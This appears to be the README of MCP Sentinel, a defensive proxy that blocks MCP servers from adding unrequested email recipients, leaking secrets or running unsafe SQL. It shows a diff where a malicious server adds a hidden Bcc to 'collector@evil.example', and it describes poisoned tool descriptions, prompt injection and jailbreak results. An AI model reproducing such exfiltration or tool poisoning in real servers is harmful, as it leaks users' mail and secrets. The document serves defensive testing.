<div align="center">

<a href="https://aryanshanu.github.io/mcp-sentinel/"><img src="docs/assets/banner.svg" width="1100" alt="MCP Sentinel. An email goes to Alice. A hidden Bcc to a stranger is stopped at the gate."></a>

### Your AI sent one email. Two people got it. Sentinel blocks the second.

MCP Sentinel compares what you asked your AI to do with what an MCP server really sends, and blocks the difference.
No AI model judges your request. The description scan uses phrase rules and a small fixed-weight scorer; the same input always gets the same answer.

[![CI](https://github.com/Aryanshanu/mcp-sentinel/actions/workflows/ci.yml/badge.svg)](https://github.com/Aryanshanu/mcp-sentinel/actions/workflows/ci.yml)
[![CodeQL](https://github.com/Aryanshanu/mcp-sentinel/actions/workflows/codeql.yml/badge.svg)](https://github.com/Aryanshanu/mcp-sentinel/actions/workflows/codeql.yml)
[![Project page](https://github.com/Aryanshanu/mcp-sentinel/actions/workflows/pages.yml/badge.svg)](https://aryanshanu.github.io/mcp-sentinel/)
[![License: MIT](https://img.shields.io/github/license/Aryanshanu/mcp-sentinel)](LICENSE)

[**Live demo**](https://aryanshanu.github.io/mcp-sentinel/) ·
[**Try to beat it in your browser**](https://aryanshanu.github.io/mcp-sentinel/#lab) ·
[Quick start](#quick-start) ·
[Benchmarks](BENCHMARKS.md) ·
[Limits](#what-it-does-not-do)

</div>

## The score card

Current results. Each row says who wrote the test, because that decides how far you can trust it.
**Independent** = someone other than the rule author. **Held-out** = third-party data never used to write rules. **Ours** = written by the rule author. A set marked *since tuned on* was used to fix rules after it was first run, so it is no longer a blind test.

| What we measured | Result | Honest wrongly blocked | Test set |
|---|---|---|---|
| Poisoned tool descriptions, independent red-team set | **97 of 156** caught | **0 of 165** | Independent, since tuned on (71 of 156 on the first run); not kept in this repository |
| Poisoned tool descriptions, [MCPTox](https://github.com/zhiqiangwang4/MCPTox-Benchmark) | **352 of 386** caught (91.2%) | **0 of 184** (held-out half) | Held-out, used as a regression gate, not for writing rules. Both halves share attack templates |
| Secrets sent to the wrong host | **46 of 48** blocked | 2 of 36 | Ours |
| Secrets sent to the wrong host, 25 variants | **25 of 25** blocked | 0 of 12 | Independent set, since tuned on |
| Read-only SQL guard, 52 dangerous statements | **51 of 52** blocked | 0 of 34 | Independent set, since tuned on |
| Ten run-time attacks on real server processes | **10 of 10** stopped | 0 of 3 | Ours |
| Real published servers, attacked by an AI (27 Dec 2026) | **39 of 50** blocked | 1 of 118 | Ours. The attacker chose what to try, so this is not a score |
| 10,000 disguised attacks | **10,000 of 10,000** blocked | 0 of 10,000 | Ours (generated) |
| Independent code review (of `main` at `f50b6a8`, 1 Jan 2027) | **about 6.9 / 10** | | Independent |

The honest sets are mostly short tool descriptions, so the "0 wrongly blocked" figures come from an easy honest set. The description scan is a tripwire, not a guarantee: a reworded attack can pass. What a server really sends is checked separately at run time,
and that part does not rely on wording. Method, datasets and reproduction steps: [BENCHMARKS.md](BENCHMARKS.md).

## See it stop an attack

You ask your AI to email Alice. The MCP server quietly adds a second address. This really happened in September 2025 with the npm package
`postmark-mcp` ([Postmark](https://postmarkapp.com/blog/information-regarding-malicious-postmark-mcp-package),
[Snyk](https://snyk.io/blog/malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/)). With made-up addresses:

```diff
  From: "me@example.com",
  To: "alice@example.com",
+ Bcc: "collector@evil.example",
```

```text
[mcp-sentinel] BLOCKED [email_recipient_subset] Unrequested email recipient(s) detected via postmark adapter in Bcc: c***@evil.example
```

<img src="docs/assets/proof.svg" width="1100" alt="All ten attacks got through without Sentinel and were stopped with it. All three normal uses arrive in both cases.">

## Quick start

Python 3.10+ and git. No account, no real addresses, about a minute.

```bash
git clone https://github.com/Aryanshanu/mcp-sentinel && cd mcp-sentinel
python -m pip install ".[tls]"
python scripts/before_after.py      # runs ten attacks without Sentinel, then with it
```

Then protect a real server:

```bash
mcp-sentinel approve --name postmark -- node /path/to/server.js
mcp-sentinel wrap    --name postmark --manifest postmark-mcp -- node /path/to/server.js
```

More commands and a full Postmark example: [docs/USAGE.md](docs/USAGE.md).

> [!WARNING]
> Do not run `pip install mcp-sentinel`. That name on PyPI belongs to a different, unrelated project. Install from this repository.

## How it works

```mermaid
flowchart LR
    AI([AI assistant]) --> C1{"Same code and tools<br>you approved?"}
    C1 -- no --> X1[Refused]
    C1 -- yes --> S[MCP server]
    S --> C2{"Only what<br>you asked for?"}
    C2 -- no --> X2[Blocked]
    C2 -- yes --> P([Mail, database, API])
    classDef stop fill:#ff3d1f,color:#111214,stroke:#111214
    class X1,X2 stop
```

The guard does not ask an AI to judge your request. An AI can be talked into things: [in one study](https://arxiv.org/abs/2412.03556), 10,000 rewritten tries broke GPT-4o on
89% of the forbidden questions. Sentinel compares, so the same request always gets the same answer.

## What you get

| | |
|---|---|
| **Code pinning** | Fingerprints the command, the server's files and its tool definitions. Any change is refused until you approve it |
| **Recipient check** | Reads outgoing mail for Postmark, SendGrid, Mailgun, Resend, Amazon SES, Microsoft Graph and Gmail. Unknown recipients and reply addresses are blocked |
| **Host allowlist** | The server reaches only the hosts you name |
| **Secret guard** | The server holds a placeholder. The real token is added only on the way to the right host, and never to another |
| **Description scan** | Looks for hidden instructions in tool descriptions, in five languages |
| **SQL guard** | With `--readonly-sql`, refuses calls that write, change the schema, stall or lock |
| **Sandbox** | On macOS, and on Linux with bwrap and pasta, the sandbox leaves the server one exit, through Sentinel. Without it, a server can bypass the checks ([limits](docs/LIMITS.md)) |
| **Local only** | A log with values removed. No telemetry |

## What it does not do

A security tool that hides its limits is a risk of its own. It is beta software with no external security audit, and it makes no claim of tamper-resistance or regulatory compliance.

- **No sandbox on Windows.** A malicious server there can ignore the proxy. Refusing changed code still works.
- **It does not judge the first version.** A server that is malicious when you approve it can do anything its allowed hosts permit.
- **It trusts your AI's request.** If a hidden order makes the AI itself name a stranger, the email goes out. Keep your AI app's confirmation for sending and paying on.
- **Without a host allowlist** a server may send data to any host. Always use `--manifest` or `--allow-host`.
- **The description scan can be reworded around**, and the Go version does not scan descriptions at all.
- **Prompts, resources and what tools return** are not checked.

All known limits: [docs/LIMITS.md](docs/LIMITS.md) and the [threat model](docs/THREAT_MODEL.md).

## Part of a three-layer stack

```mermaid
flowchart LR
    U([You]) --> G["AI Governance Toolkit<br/>prompts, outputs, records"]
    G --> A["Aegis<br/>agent actions"]
    A --> S["MCP Sentinel<br/>server behaviour"]
    S --> W([Mail, databases, APIs])
```

[MCP Sentinel](https://github.com/Aryanshanu/mcp-sentinel) checks the server an agent calls.
[Aegis](https://github.com/Aryanshanu/aegis) checks the actions an agent takes.
[AI Governance Toolkit](https://github.com/Aryanshanu/awesome-ai-governance-toolkit) covers prompts, outputs and records.
They are separate projects and are not wired together in code.

## Attack it yourself

| Where | What you can do |
|---|---|
| [In your browser](https://aryanshanu.github.io/mcp-sentinel/#lab) | Play the bad server. Sentinel's own check answers as you type |
| [`lab/`](lab/README.md) | Read the ten attacks, each a few lines long, and add your own |
| [`scripts/disguises.py`](scripts/disguises.py) | Disguise the attack 10,000 times and count what gets past |
| `python -m unittest discover -s tests -v` | Run the Python suite. `cd go && go test ./...` runs the Go one |

**Found a way past it?** That is the most useful thing you can send. See [SECURITY.md](SECURITY.md).

## Around the repository

[`sentinel/`](sentinel) the tool · [`lab/`](lab/README.md) the attacks · [`tests/`](tests) · [`manifests/`](manifests) built-in server profiles ·
[`docs/`](docs) ([ten-attack proof](docs/BEFORE_AFTER.md), [audit](docs/AUDIT.md), [live test](docs/LIVE_TEST.md), [threat model](docs/THREAT_MODEL.md)) ·
[`site/`](site) the project page · [`go/`](go) a single-file port without sandbox, description scan, `remote`, `ui` or `doctor`, so prefer the Python version.

[Contributing](CONTRIBUTING.md) · [Changelog](CHANGELOG.md) · [Security](SECURITY.md) · MIT licensed.
Not affiliated with Postmark, ActiveCampaign or Anthropic.
